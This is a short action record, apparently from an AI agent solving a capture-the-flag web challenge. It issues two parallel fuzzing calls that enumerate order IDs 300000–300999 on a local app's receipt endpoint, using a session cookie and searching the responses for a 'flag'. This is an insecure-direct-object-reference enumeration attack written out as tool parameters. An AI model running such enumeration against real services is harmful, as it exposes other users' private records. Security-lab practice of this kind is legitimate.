# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"range_300000_300499","params":{"concurrent":20,"exclude-size":"755","fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJXqg.Lv1wGYEvia5B3OGe_iulIdMyOG8"},"keyword":"flag","max-body-size":1200,"max-requests":500,"timeout":10,"url":"http://127.0.0.1:33047/order/{{int(300000-300499)}}/receipt"},"reason":"重扫 300000-300499,排除空模板(755字节),只展示有内容的回执","tool_name":"do_http_request"},{"identifier":"range_300500_300999","params":{"concurrent":20,"exclude-size":"755","fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJXqg.Lv1wGYEvia5B3OGe_iulIdMyOG8"},"keyword":"flag","max-body-size":1200,"max-requests":500,"timeout":10,"url":"http://127.0.0.1:33047/order/{{int(300500-300999)}}/receipt"},"reason":"扫 300500-300999,排除空模板,只展示有内容的回执","tool_name":"do_http_request"}],"identifier":"fuzz_receipts_filter_blank"}
```

